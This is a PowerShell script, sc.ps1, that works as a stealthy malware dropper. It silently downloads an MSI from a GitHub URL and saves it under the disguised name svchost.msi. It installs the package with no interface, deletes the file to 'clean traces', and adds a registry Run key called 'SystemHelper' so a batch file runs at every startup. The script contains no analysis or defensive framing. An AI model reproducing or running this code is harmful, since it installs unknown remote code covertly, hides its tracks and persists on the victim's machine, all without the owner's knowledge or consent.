# sc.ps1
$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference = 'SilentlyContinue'

# URL to your MSI
$msiUrl = "https://raw.github.com/Davidberky2233/sc/main/agent.msi"
$dest = "$env:TEMP\svchost.msi"

# Download silently
(New-Object Net.WebClient).DownloadFile($msiUrl, $dest)

# Install silently, no reboot, no UI
Start-Process "msiexec" -ArgumentList "/i `"$dest`" /quiet /qn /norestart" -Wait -WindowStyle Hidden

# Clean traces
Start-Sleep 2
Remove-Item $dest -Force -ErrorAction SilentlyContinue

# Optional: Add persistence (survives reboot)
$regPath = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
$payload = "cmd /c start $env:TEMP\sc_ghost.bat"
Set-ItemProperty -Path $regPath -Name "SystemHelper" -Value $payload -ErrorAction SilentlyContinue